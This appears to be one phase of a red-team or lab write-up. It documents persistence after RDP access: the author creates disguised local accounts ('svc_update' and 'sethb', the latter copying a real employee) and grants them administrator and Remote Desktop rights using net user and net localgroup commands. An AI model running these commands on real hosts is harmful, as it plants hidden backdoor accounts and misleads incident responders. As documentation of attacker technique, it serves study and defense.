# Phase 3: Persistence & Privilege Escalation — Account Creation

## Objective
Establish a secondary, durable foothold on the host that doesn't depend on the brute-forced credentials, in case the original account is reset or the login is noticed.

## Technique
**Create Account: Local Account** — [T1136.001](https://attack.mitre.org/techniques/T1136/001/)\
**Account Manipulation** — [T1098](https://attack.mitre.org/techniques/T1098/)\
**Tactics:** Persistence, Privilege Escalation


## What I Did

After gaining RDP access in Phase 2, I first ran `net user` to enumerate the existing local accounts on the host. This is a standard discovery step — before creating a disguised account, it helps to know what "normal" accounts already look like on the system:

```cmd
net user
```

This revealed an existing legitimate account for a user named **Seth Barack**.

I then created two new local accounts:

```cmd
net user svc_update <password> /add
net user sethb <password> /add
```

- **`svc_update`** — named to resemble a legitimate Windows service account, intended to blend in with normal system accounts and avoid drawing attention during a casual review of user lists.
- **`sethb`** — created to mimic the real employee **Seth Barack**, found during the `net user` enumeration above. The goal was to make the account look like it belonged to a genuine, existing employee rather than an attacker-created one.

### Privilege escalation
Both accounts were then added to the local **Administrators** group, granting full control of the host, and to the **Remote Desktop Users** group, ensuring both could log in remotely regardless of the original foothold's status:

```cmd
net localgroup administrators svc_update /add
net localgroup administrators sethb /add
net localgroup "Remote Desktop Users" svc_update /add
net localgroup "Remote Desktop Users" sethb /add
```

## Notes
- `svc_update` relies on blending in as a **system/service** account; `sethb` relies on blending in as a **real person**. Together they test two different evasion assumptions a defender might make — "that's probably just a service" vs. "that's probably just Seth logging in."
- Impersonating a real username is a notable technique: it can survive a casual audit of account names, and in a real environment could also create confusion during incident response if investigators initially assume activity under `sethb` was performed by the actual employee.
- Creating **multiple** backdoor accounts reflects a real adversary pattern: redundancy in case one is discovered and removed.
